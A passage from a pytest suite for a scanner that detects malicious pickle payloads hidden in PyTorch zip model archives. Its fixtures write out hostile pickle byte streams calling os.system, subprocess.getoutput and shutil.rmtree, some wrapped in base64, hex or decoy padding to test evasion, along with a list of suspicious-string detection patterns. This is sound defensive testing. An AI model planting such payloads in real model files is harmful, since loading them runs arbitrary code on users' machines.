            signal = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
        else:
            signal = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    elif scan_kind in {"inst", "inst_local"}:
        value = b"K(" + b"i!" * repeats + (b"(imod\nrun\n." if security_signal else b"N.")
        signal = (
            PyTorchZipScanner._raw_nested_proto0_inst_with_prior_window_mark_seen(value, 0, len(value), [64])
            if scan_kind == "inst"
            else PyTorchZipScanner._raw_nested_proto0_inst_ref_seen(value, [64])
        )
    elif scan_kind == "memo_tail":
        value = b"g0\n" + b"K\x93" * repeats + (b"\x93." if security_signal else b"N.")
        signal = PyTorchZipScanner._prior_context_has_later_stack_dependent_security_opcode(value, 0)
    elif scan_kind == "prior_mark":
        value = b"K(" * repeats + (b"(" if security_signal else b"N.")
        mark = PyTorchZipScanner._raw_nested_prior_mark_outside_literal(value, 0, len(value))
        assert mark == (len(value) - 1 if security_signal else -1)
        signal = mark >= 0
    else:
        prefix = b"S'mod'\np0\n" + b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
        value = prefix + b"Kh" * repeats + (b"g0\n\x93)R." if security_signal else b"N.")
        signal = PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(value, len(prefix), [64])

    assert signal is security_signal
    assert searched_bytes <= 16 * len(value)


@pytest.mark.parametrize("text_protocol", ["string", "unicode", "binstring", "short_binstring"])
@pytest.mark.parametrize("stack_state", ["live", "popped"])
@pytest.mark.parametrize("leading_noise", [b"", b"!bad!"])
@pytest.mark.parametrize("padding_pairs", [4200, 33_000])
@pytest.mark.parametrize("fail_closed_on_candidate_budget", [False, True])
def test_pytorch_zip_exhausted_candidates_preserve_direct_stack_global_operands(
    tmp_path: Path,
    text_protocol: str,
    stack_state: str,
    leading_noise: bytes,
    padding_pairs: int,
    fail_closed_on_candidate_budget: bool,
) -> None:
    operands = {
        "string": b"S'mod'\nS'run'\n",
        "unicode": b"Vmod\nVrun\n",
        "binstring": b"T\x03\x00\x00\x00modT\x03\x00\x00\x00run",
        "short_binstring": b"U\x03modU\x03run",
    }[text_protocol]
    if stack_state == "popped":
        operands += b"00"
    decoys = b"(1" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    value = leading_noise + operands + decoys + b"N0" * padding_pairs + b"\x93."
    security_signal = stack_state == "live"

    assert (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, fail_closed_on_candidate_budget=fail_closed_on_candidate_budget
        )
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "live-stack.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("memo_key", [0, 1])
def test_pytorch_zip_binput_boundary_preserves_live_binget(tmp_path: Path, memo_key: int) -> None:
    prefix = b"S'run'\np0\n0S'mod'\n"
    prefix += b"(1" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    value = prefix + b"N0" * 4200 + b"qhh" + bytes([memo_key]) + b"\x93."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is (memo_key == 0)
    result = _scan_referenced_float_storage_blob(tmp_path, "binput-boundary.pt", b"X\xff\xff\xff\x7f" + value)
    if memo_key == 0:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize(
    ("prefix", "security_signal"),
    [
        (b"S'mod'\nS'run'\n", True),
        (b"S'mod'\nS'run'\n00", False),
        (b"S'mod'\nS'run'\n.", False),
        (b"S'mod'\nS'run'\n!", False),
        (b"S'mod'\nS'run'\n1", False),
        (b"S'mod'\nS'run'\n(1", True),
        (b"S'mod'\nS'run'\n(0", True),
        (b"S'mod'\nS'run'\n(0N1", False),
        (b"S'mod'\nS'run'\n\x86", False),
        (b"S'mod'\nS'run'\n]Naa", False),
        (b"S'mod'\nS'run'\n](NNe0", True),
        (b"S'mod'\nS'run'\n\x94", True),
        (b"S'mod'\n2", True),
        (b"S'mod'\n0I3\nI4\n", False),
    ],
)
@pytest.mark.parametrize("truncated_operand", [b"", b"K", b"Vunfinished", b"X\xff\x00\x00\x00unfinished"])
def test_pytorch_zip_truncated_text_context_tracks_live_operands(
    prefix: bytes, security_signal: bool, truncated_operand: bytes
) -> None:
    limit = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    padding_size = limit - len(prefix) - len(truncated_operand)
    padding = b"N0" * (padding_size // 2) + b"N" * (padding_size % 2)
    candidate = prefix + padding + truncated_operand

    assert PyTorchZipScanner._truncated_text_pickle_has_live_string_operands(candidate) is security_signal


@pytest.mark.parametrize(
    "operands",
    [
        b"X\x03\x00\x00\x00modX\x03\x00\x00\x00run",
        b"\x8c\x03mod\x8c\x03run",
        b"\x8d\x03\x00\x00\x00\x00\x00\x00\x00mod\x8d\x03\x00\x00\x00\x00\x00\x00\x00run",
    ],
)
@pytest.mark.parametrize("popped", [False, True])
def test_pytorch_zip_binary_unicode_context_preserves_live_operands(operands: bytes, popped: bool) -> None:
    prefix = operands + (b"00" if popped else b"")
    value = prefix + b"(1" * 65 + b"N0" * 4200 + b"\x93."

    assert PyTorchZipScanner._raw_nested_text_candidate_has_later_security_context(value, 0) is (not popped)
    # The separate incomplete-binary-prefix guard remains conservative for long
    # inputs even when this particular stack has been emptied.
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is True
    if popped:
        assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(prefix + b"N.") is False


def test_pytorch_zip_encoded_nested_pickle_route_ignores_base64_marker_density_noise() -> None:
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(b"a" * 512) is False


def test_pytorch_zip_encoded_nested_pickle_route_scans_budget_exhausted_dangerous_global() -> None:
    payload = (b"c\xff" * 100) + b"csubprocess\ngetoutput\n(S'id'\ntR."
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(payload)) is True


def test_pytorch_zip_encoded_nested_pickle_route_fails_closed_after_decoy_markers() -> None:
    nested_pickle = b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x02id\x85R."
    payload = (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + nested_pickle

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(payload)) is True
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(binascii.hexlify(payload)) is True


def test_pytorch_zip_raw_nested_binary_route_fails_closed_for_long_headerless_prefix() -> None:
    payload = _pickle_short_binunicode(b"os") + _pickle_short_binunicode(b"system") + (b"N0" * 5000) + b"\x93)R."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(payload) is True


def test_pytorch_zip_raw_nested_binary_route_scans_headerless_scalar_magic_name() -> None:
    payload = _pickle_short_binunicode(b"__del__") + b"."

    assert PyTorchZipScanner._raw_nested_binary_candidate_should_scan(payload, candidate_is_prefix=False) is True


def test_pytorch_zip_storage_literal_route_uses_pickle_engine_magic_names() -> None:
    for benign_literal in (b"__version__", b"__metadata__", b"__a__"):
        assert PyTorchZipScanner._literal_value_has_storage_scan_signal(benign_literal) is False

    assert PyTorchZipScanner._literal_value_has_storage_scan_signal(b"__del__") is True


def test_pytorch_zip_storage_literal_route_normalizes_lone_cr_line_continuation() -> None:
    assert PyTorchZipScanner._literal_value_has_storage_scan_signal(b"os.\\\rsystem('id')") is True


def test_pytorch_zip_encoded_nested_pickle_route_fails_closed_after_candidate_budget_gap() -> None:
    nested_pickle = b"cshutil\nrmtree\n(S'/tmp/modelaudit'\ntR."
    payload = (
        (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + (b"Z" * 9000) + nested_pickle
    )

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(payload)) is True
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(binascii.hexlify(payload)) is True


def test_pytorch_zip_encoded_nested_pickle_route_preserves_prior_mark_inst_context() -> None:
    payload = (
        b"("
        + (b"c\xff" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1))
        + b"g0\n"
        + (b"N" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES + 64))
        + b"ishutil\nrmtree\n"
    )
    near_match = b"!" + payload[1:]

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(payload)) is True
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(near_match)) is False

    # Printable decoys would form a valid GLOBAL lookup across the following newlines.
    punctuated_global = near_match[1:].replace(b"\xff", b"!")
    module_end = punctuated_global.index(b"\n")
    name_end = punctuated_global.index(b"\n", module_end + 1)
    seen_names: list[tuple[str, str]] = []

    class NameRecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen_names.append((module, name))
            return object

    NameRecordingUnpickler(io.BytesIO(punctuated_global[: name_end + 1] + b".")).load()
    assert seen_names == [
        (punctuated_global[1:module_end].decode(), punctuated_global[module_end + 1 : name_end].decode())
    ]
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(punctuated_global))


def test_pytorch_zip_raw_nested_memo_context_ignores_lone_old_marker() -> None:
    search_start = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 32
    value = b"p" + (b"!" * (search_start - 1)) + b"h\x00\x93."

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            value,
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )


def test_pytorch_zip_raw_nested_memo_context_ignores_get_bytes_inside_literal() -> None:
    memo_prefix = b"\x80\x04N\x94."
    search_start = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 32
    literal_payload = b"!" * 32 + b"h\x00\x93." + b"!" * 32
    literal = b"B" + len(literal_payload).to_bytes(4, "little") + literal_payload + b"."
    value = memo_prefix + (b"!" * (search_start - len(memo_prefix))) + literal

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            value,
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )


def test_pytorch_zip_encoded_nested_pickle_route_scans_later_structural_windows() -> None:
    long_literal = b"X" + (70_000).to_bytes(4, "little") + (b"A" * 70_000)
    payload = (
        (b"U\x00" + b"0") * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
        + long_literal
        + b"X\x02\x00\x00\x00osX\x06\x00\x00\x00system\x93)R."
    )
    near_match = (
        (b"U\x00" + b"0") * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
        + long_literal
        + b"X\x02\x00\x00\x00osX\x06\x00\x00\x00system."
    )

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(payload)) is True
    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(near_match)) is False


def test_pytorch_zip_raw_nested_budget_recovery_collects_later_memo_streams() -> None:
    decoy_stream = b"S'decoy'\np9\n."
    real_memo_stream = b"S'safe_module'\np0\nS'safe_name'\np1\nS'safe_arg'\np2\n"
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    gap = b"B" + (9 * 1024).to_bytes(4, "little") + (b"A" * (9 * 1024)) + b"0"
    payload = decoy_stream + real_memo_stream + decoys + b"g0\n" + gap + b"g1\n\x93g2\n\x85R."
    near_match = decoy_stream + real_memo_stream + decoys + b"g0\n" + gap + b"g1\n."
    search_start = payload.index(b"g0\n")

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            payload,
            search_start=search_start,
        )
        is True
    )
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            near_match,
            search_start=search_start,
        )
        is False
    )


def test_pytorch_zip_raw_nested_budget_recovery_skips_literal_noise_before_memos() -> None:
    decoy_payload = b"U!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    decoy_stream = b"B" + len(decoy_payload).to_bytes(4, "little") + decoy_payload + b"."
    real_memo_stream = b"S'safe_module'\np0\nS'safe_name'\np1\nS'safe_arg'\np2\n"
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    gap = b"B" + (9 * 1024).to_bytes(4, "little") + (b"A" * (9 * 1024)) + b"0"
    payload = decoy_stream + real_memo_stream + decoys + b"g0\n" + gap + b"g1\n\x93g2\n\x85R."
    near_match = decoy_stream + real_memo_stream + decoys + b"g0\n" + gap + b"g1\n."
    search_start = payload.index(b"g0\n")

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            payload,
            search_start=search_start,
        )
        is True
    )
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            near_match,
            search_start=search_start,
        )
        is False
    )


def test_pytorch_zip_raw_nested_budget_recovery_scans_intermediate_prefix_memo_windows() -> None:
    prefix_budget = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES * 4
    real_memo_stream = b"S'safe_module'\np0\nS'safe_name'\np1\nS'safe_arg'\np2\n"
    middle_prefix = b"!" * (prefix_budget + 17) + real_memo_stream + b"!" * (prefix_budget + 19)
    gap = b"B" + (9 * 1024).to_bytes(4, "little") + (b"A" * (9 * 1024)) + b"0"
    suffix = b"g0\n" + gap + b"g1\n\x93g2\n\x85R."
    value = middle_prefix + suffix
    near_match = (b"!" * len(middle_prefix)) + suffix
    search_start = len(middle_prefix)

    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            value,
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is True
    )
    assert (
        PyTorchZipScanner._raw_nested_suffix_uses_prior_memo_security_context(
            near_match,
            search_start,
            [pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES],
        )
        is False
    )


def test_pytorch_zip_encoded_nested_pickle_route_preserves_prior_memo_across_later_windows() -> None:
    decoy_stream = b"S'decoy'\np9\n."
    real_memo_stream = b"S'safe_module'\np0\nS'safe_name'\np1\nS'safe_arg'\np2\n"
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    gap = b"B" + (9 * 1024).to_bytes(4, "little") + (b"A" * (9 * 1024)) + b"0"
    payload = decoy_stream + real_memo_stream + decoys + b"g0\n" + gap + b"g1\n\x93g2\n\x85R."

    assert PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(base64.b64encode(payload)) is True


def test_pytorch_zip_base64_literal_text_route_scans_middle_windows_without_size_only_signal() -> None:
    assert pytorch_zip_scanner_module._LITERAL_MATCHER.matches(base64.b64encode(b"B" * 80_000)) is False
    value = base64.b64encode(b"B" * 40_000 + b'os.system("id")' + b"B" * 40_000)

    assert pytorch_zip_scanner_module._LITERAL_MATCHER.matches(value) is True


@pytest.mark.parametrize(
    ("literal", "expected_verdict", "expect_suspicious_string"),
    [
        (b"OS . system('id')", "suspicious", True),
        (b"__import__", "suspicious", True),
        (b"Code\xa0__lazy_import__('example').resolve()", "suspicious", True),
        (b"B" * 16 + b" " + base64.b64encode(b"__lazy_import__('example')"), "suspicious", True),
        (base64.b64encode(b"__lazy_import__('example')") + b"=", "suspicious", True),
        (base64.b64encode(b"f=(exec);f('0')"), "suspicious", True),
        (b"__lazy_import__(name) returns a\\\n proxy. ", "clean", False),
        (b'importlib.import_module("os")', "suspicious", True),
        (b"getattr(obj, 'system')", "malicious", False),
        (b"getattr(getattr(obj, key), arg)", "malicious", True),
        (b"joblib.load(path)", "suspicious", True),
        (b"copyreg.add_extension(module, name, code)", "suspicious", True),
        (b'eval.__call__("1")', "suspicious", True),
        (b"fn.__code__.co_consts", "suspicious", True),
        (b"obj.__getattribute__('name')", "suspicious", True),
        (b"obj.__getattr__('name')", "suspicious", True),
        (b"obj.__getitem__('name')", "suspicious", True),
        (b"path.__fspath__()", "suspicious", True),
        (b"cls.__bases__", "suspicious", True),
        (b"ZX\nZh\nbC\nh4\nKQ\n==", "suspicious", True),
        (b"A" * 100 + b"==" + base64.b64encode(b'os.system("id")'), "suspicious", True),
    ],
    ids=[
        "spaced-os-system",
        "dunder-import",
        "lazy-import",
        "base64-lazy-import",
        "base64-lazy-import-extra-padding",
        "base64-exec-alias",
        "lazy-import-docs",
        "importlib-import-module",
        "getattr-system",
        "nested-getattr",
        "joblib-load",
        "copyreg-extension",
        "magic-call",
        "magic-code",
        "magic-getattribute",
        "magic-getattr",
        "magic-getitem",
        "magic-fspath",
        "magic-bases",
        "wrapped-base64",
        "base64-after-padding",
    ],
)
def test_pytorch_zip_discovery_routes_scalar_literals_with_full_suspicious_string_policy(
    tmp_path: Path,
    literal: bytes,
    expected_verdict: str,
    expect_suspicious_string: bool,
) -> None:
    model_path = tmp_path / "referenced_scalar_literal_suspicious_string_policy.pt"
    storage_blob = _proto0_string_literal(literal)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == expected_verdict
    if expect_suspicious_string:
        assert any(
            issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
            and issue.details.get("pickle_filename") == "archive/data/0"
            for issue in result.issues
        )


def test_pytorch_zip_literal_suspicious_text_preservation_streams_literals() -> None:
    clean_prefix = b"".join(b"S'benign'\n0" for _ in range(2000))
    suspicious_tail = b"S'os.\\\\\\nsystem'\n."

    assert PyTorchZipScanner._complete_pickle_literal_member_has_line_continuation_suspicious_text(
        clean_prefix + suspicious_tail
    )


def test_pytorch_zip_literal_suspicious_text_preservation_budget_exhaustion_fails_closed(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PICKLE_LITERAL_PRESERVATION_MAX_OPCODES", 8)
    member_result = ScanResult(scanner_name="pickle")
    member_result.metadata["pickle_verdict"] = "clean"
    member_result.finish(success=True)
    payload = b"".join(b"S'benign'\n0" for _ in range(20)) + b"S'benign'\n."

    PyTorchZipScanner._preserve_literal_suspicious_text_finding(
        member_result,
        payload,
        pickle_source="model.pt:archive/data/0",
        pickle_filename="archive/data/0",
    )

    assert member_result.success is False
    assert member_result.metadata["pickle_verdict"] == "unknown"
    assert member_result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_literal_preservation_incomplete" in member_result.metadata["scan_outcome_reasons"]
    preservation_checks = [check for check in member_result.checks if check.name == "Suspicious Literal Preservation"]
    assert len(preservation_checks) == 1
    assert preservation_checks[0].details["analysis_incomplete"] is True
    assert preservation_checks[0].details["scan_outcome_reason"] == "pytorch_zip_literal_preservation_incomplete"


def test_pytorch_zip_preserved_suspicious_literal_uses_rule_code() -> None:
    member_result = ScanResult(scanner_name="pickle")
    member_result.metadata["pickle_verdict"] = "clean"

    PyTorchZipScanner._add_preserved_suspicious_literal_finding(
        member_result,
        pickle_source="model.pt:archive/data/0",
        pickle_filename="archive/data/0",
    )

    suspicious_checks = [check for check in member_result.checks if check.name == "Suspicious String Literal"]
    assert len(suspicious_checks) == 1
    assert suspicious_checks[0].rule_code == "S905"
    assert RuleRegistry.get_rule(suspicious_checks[0].rule_code) is not None
    assert suspicious_checks[0].status == CheckStatus.FAILED
    assert suspicious_checks[0].severity == IssueSeverity.WARNING
    assert member_result.metadata["pickle_verdict"] == "suspicious"


def test_pytorch_zip_preserved_suspicious_literal_honors_rule_config() -> None:
    suppressed = ModelAuditConfig()
    suppressed.suppress = {"S905"}
    set_config(suppressed)
    suppressed_result = ScanResult(scanner_name="pickle")
    suppressed_result.metadata["pickle_verdict"] = "clean"

    PyTorchZipScanner._add_preserved_suspicious_literal_finding(
        suppressed_result,
        pickle_source="model.pt:archive/data/0",
        pickle_filename="archive/data/0",
    )

    assert not [check for check in suppressed_result.checks if check.name == "Suspicious String Literal"]
    assert suppressed_result.metadata["pickle_verdict"] == "clean"

    info_override = ModelAuditConfig()
    info_override.severity = {"S905": Severity.INFO}
    set_config(info_override)
    info_result = ScanResult(scanner_name="pickle")
    info_result.metadata["pickle_verdict"] = "clean"

    PyTorchZipScanner._add_preserved_suspicious_literal_finding(
        info_result,
        pickle_source="model.pt:archive/data/0",
        pickle_filename="archive/data/0",
    )

    suspicious_checks = [check for check in info_result.checks if check.name == "Suspicious String Literal"]
    assert len(suspicious_checks) == 1
    assert suspicious_checks[0].rule_code == "S905"
    assert suspicious_checks[0].severity == IssueSeverity.INFO
    assert info_result.metadata["pickle_verdict"] == "clean"


def test_pytorch_zip_discovery_scans_whitespace_hex_nested_pickle_literal(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_hex_nested_pickle.pt"
    encoded = binascii.hexlify(b"cposix\nsystem\n)R.")
    storage_blob = _proto0_string_literal(encoded[:8] + b" " + encoded[8:])
    _assert_referenced_storage_critical(model_path, storage_blob)


@pytest.mark.parametrize("separator", [b"!", b"@"], ids=["bang", "at"])
def test_pytorch_zip_discovery_scans_punctuation_base64_nested_pickle_literal(
    tmp_path: Path,
    separator: bytes,
) -> None:
    model_path = tmp_path / "referenced_scalar_literal_punctuation_base64_nested_pickle.pt"
    encoded = base64.b64encode(b"cposix\nsystem\n)R.")
    punctuated = separator.join(encoded[index : index + 4] for index in range(0, len(encoded), 4))
    storage_blob = _proto0_string_literal(punctuated)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_raw_nested_literal_candidates_fail_closed_after_budget(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    no_security_opcode = create_autospec(lambda _candidate: False, return_value=False)

    monkeypatch.setattr(PyTorchZipScanner, "_has_security_relevant_pickle_opcode", staticmethod(no_security_opcode))

    value = b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False
    assert no_security_opcode.call_count == pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES


def test_pytorch_zip_raw_nested_literal_routes_extension_operand_after_budget_exhaustion() -> None:
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
        _budget_exhausted_headerless_extension_literal()
    )


def test_pytorch_zip_raw_nested_literal_routes_extension_before_unknown_opcode() -> None:
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(b"\x82\x01\xff") is True


def test_pytorch_zip_raw_nested_literal_preserves_text_marker_after_budget_exhaustion() -> None:
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(_budget_exhausted_truncated_inst_literal())


def test_pytorch_zip_raw_nested_literal_scans_nested_literal_payload_security_stream() -> None:
    nested_payload = b"\x8c\x02os\x8c\x06system\x93)R."
    nested_literal = b"C" + bytes([len(nested_payload)]) + nested_payload + b"."
    outer_payload = b"!" * 32 + nested_literal + b"!" * 32
    outer_literal = b"B" + len(outer_payload).to_bytes(4, "little") + outer_payload + b"."
    near_match_payload = b"\x8c\x02os\x8c\x06system."
    near_match_nested_literal = b"C" + bytes([len(near_match_payload)]) + near_match_payload + b"."
    near_match_outer_payload = b"!" * 32 + near_match_nested_literal + b"!" * 32
    near_match_outer_literal = b"B" + len(near_match_outer_payload).to_bytes(4, "little")
    near_match_outer_literal += near_match_outer_payload + b"."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(outer_literal) is True
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(near_match_outer_literal) is False


def test_pytorch_zip_raw_nested_literal_scans_security_start_inside_spanning_literal() -> None:
    padding = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES + 32)
    nested_payload = b"cevilmod\nrun\n)R."
    outer_payload = padding + nested_payload + b"!" * 32
    outer_literal = b"B" + len(outer_payload).to_bytes(4, "little") + outer_payload + b"."
    near_match_payload = padding + b"safe_text\nrun\n!!." + b"!" * 32
    near_match_outer_literal = b"B" + len(near_match_payload).to_bytes(4, "little")
    near_match_outer_literal += near_match_payload + b"."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(outer_literal) is True
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(near_match_outer_literal) is False


def test_pytorch_zip_raw_nested_literal_scans_payload_that_borrows_enclosing_stop() -> None:
    nested_payload = b"cos\nsystem\n)R"
    outer_literal = b"B" + len(nested_payload).to_bytes(4, "little") + nested_payload + b"."
    near_match_payload = b"!os\nsystem\n)!"
    near_match_outer_literal = b"B" + len(near_match_payload).to_bytes(4, "little") + near_match_payload + b"."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(outer_literal) is True
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(near_match_outer_literal) is False


def test_pytorch_zip_raw_nested_literal_scans_payload_continuation_to_stop() -> None:
    nested_payload = b"cos\nsystem\n)R"
    outer_literal = b"B" + len(nested_payload).to_bytes(4, "little") + nested_payload + b"\x94."
    near_match_payload = b"!os\nsystem\n)R"
    near_match_outer_literal = b"B" + len(near_match_payload).to_bytes(4, "little") + near_match_payload + b"\x94."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(outer_literal) is True
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(near_match_outer_literal) is False


def test_pytorch_zip_raw_nested_literal_parses_continuation_operands_to_stop() -> None:
    nested_payload = b"cos\nsystem\n)R"
    continuation = b"\x8c\x01.0."
    outer_literal = b"B" + len(nested_payload).to_bytes(4, "little") + nested_payload + continuation
    near_match_payload = b"!os\nsystem\n)R"
    near_match_outer_literal = b"B" + len(near_match_payload).to_bytes(4, "little") + near_match_payload
    near_match_outer_literal += continuation

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(outer_literal) is True
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(near_match_outer_literal) is False


def test_pytorch_zip_raw_nested_literal_ignores_persid_marker_inside_long_operand() -> None:
    long_payload = b"P" + (b"!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES + 32))
    long_operand = b"\x8b" + len(long_payload).to_bytes(4, "little") + long_payload + b"."
    positive_persid = b"\x8b\x01\x00\x00\x00xPstorage-key\n."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(long_operand) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(positive_persid) is True


@pytest.mark.parametrize("after_budget", [False, True])
def test_pytorch_zip_raw_nested_literal_ignores_security_pickle_inside_long_operand(after_budget: bool) -> None:
    long_payload = b"cos\nsystem\n)R."
    long_operand = b"\x8b" + len(long_payload).to_bytes(4, "little") + long_payload + b"."
    positive_after_long = b"\x8b\x01\x00\x00\x00x" + long_payload
    prefix = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1) if after_budget else b""

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(prefix + long_operand) is False
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(prefix + positive_after_long) is True


@pytest.mark.parametrize(
    "numeric",
    [
        b"JP\x00\x00\x00",
        b"KP",
        b"MP\x00",
        b"GP\x00\x00\x00\x00\x00\x00\x00",
        b"NqP",
        b"NrP\x00\x00\x00",
        b"NqP0hP",
        b"NrP\x00\x00\x000jP\x00\x00\x00",
    ],
)
@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("hidden_pickle", [False, True])
def test_pytorch_zip_storage_numeric_operands_preserve_following_security_stream(
    tmp_path: Path, numeric: bytes, later_window: bool, hidden_pickle: bool
) -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    padding = b"!" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES if later_window else 0)
    suffix = b"0cos\nsystem\n)R." if hidden_pickle else b"."
    storage = b"X\xff\xff\xff\x7f" + decoys + padding + numeric + suffix + b"!" * 9000

    result = _scan_referenced_float_storage_blob(tmp_path, "numeric-operand.pt", storage)

    if hidden_pickle:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("hidden_pickle", [False, True])
@pytest.mark.parametrize("outer_windows", [1, 6])
def test_pytorch_zip_storage_fake_long_header_cannot_mask_later_window(
    tmp_path: Path, hidden_pickle: bool, outer_windows: int
) -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
